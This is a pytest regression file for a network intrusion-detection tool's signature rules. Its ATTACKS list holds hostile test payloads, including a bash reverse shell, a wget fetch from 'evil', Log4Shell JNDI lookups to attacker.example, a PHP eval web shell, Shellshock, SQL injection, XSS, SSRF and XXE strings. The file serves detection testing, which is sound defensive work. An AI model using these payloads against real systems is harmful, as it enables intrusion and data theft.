"""Regression tests for signatures/rules.yaml.

Each rule must catch a realistic attack payload, and benign traffic must not
trigger any rule. Patterns are run through the from-scratch Aho-Corasick matcher
exactly as DetectionPipeline loads them.
"""

from pathlib import Path

import pytest
import yaml

from packetsentry.detection.aho_corasick import AhoCorasick

RULES_PATH = Path(__file__).parent.parent / "signatures" / "rules.yaml"


def _load_rules() -> list[dict]:
    """Return the payload_signature policies from rules.yaml."""
    with open(RULES_PATH, encoding="utf-8") as f:
        doc = yaml.safe_load(f)
    return [p for p in doc["policies"] if p.get("type") == "payload_signature"]


def _build_matcher() -> tuple[AhoCorasick, dict[str, str]]:
    """Build a matcher over every rule pattern and a pattern -> rule-name map."""
    matcher = AhoCorasick()
    owner: dict[str, str] = {}
    for rule in _load_rules():
        for pattern in rule["patterns"]:
            matcher.add_pattern(pattern)
            owner[pattern.lower()] = rule["name"]
    matcher.build()
    return matcher, owner


MATCHER, OWNER = _build_matcher()


def _rules_hit(payload: bytes) -> set[str]:
    """Return the names of every rule whose patterns occur in payload."""
    return {OWNER.get(name.lower(), name) for name in MATCHER.match_names(payload)}


ATTACKS: list[tuple[str, bytes]] = [
    ("SQL Injection", b"GET /item?id=1' OR '1'='1 HTTP/1.1"),
    ("SQL Injection", b"id=1 union select username,password from users"),
    ("XSS Attempt", b"q=<ScRiPt>alert(1)</script>"),
    ("Command Injection", b"host=8.8.8.8; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
    ("Path Traversal", b"GET /../../../etc/passwd HTTP/1.1"),
    ("RCE Patterns", b"cmd=wget http://evil/x.sh; chmod +x x.sh"),
    ("Log4Shell", b"User-Agent: ${jndi:ldap://attacker.example/a}"),
    ("Log4Shell", b"X-Api: ${${lower:j}ndi:ldap://x/a}"),
    ("Log4Shell", b"X: ${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}"),
    ("Shellshock", b"User-Agent: () { :; }; /bin/bash -c 'id'"),
    ("Shellshock", b"Referer: () { ignored; }; echo vulnerable"),
    ("DNS Tunneling", b"dnscat.abcdef.example.com"),
    ("SSH Automated Tool Detection", b"SSH-2.0-paramiko_3.4.0"),
    ("Web Shell", b"<?php eval(base64_decode($_POST['x'])); ?>"),
    ("SSRF Attempt", b"url=http://169.254.169.254/latest/meta-data/"),
    ("XXE Injection", b'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'),
]

BENIGN: list[bytes] = [
    b"GET /index.html HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0",
    b'POST /api/login {"user":"bob"}',
    b'<link rel="stylesheet" href="app.css">',
    b"var f = function() { return 1; }; setTimeout(() => {}, 0);",
    b'{"handler": "onClick() { submit(); }"}',
]


def test_twelve_rules_loaded() -> None:
    """rules.yaml ships 12 payload-signature rules."""
    assert len(_load_rules()) == 12


@pytest.mark.parametrize(("rule", "payload"), ATTACKS)
def test_rule_catches_attack(rule: str, payload: bytes) -> None:
    """Every rule fires on a realistic payload for its attack."""
    assert rule in _rules_hit(payload)


@pytest.mark.parametrize("payload", BENIGN)
def test_benign_traffic_not_flagged(payload: bytes) -> None:
    """Ordinary HTTP and JavaScript must not trigger any signature."""
    assert _rules_hit(payload) == set()
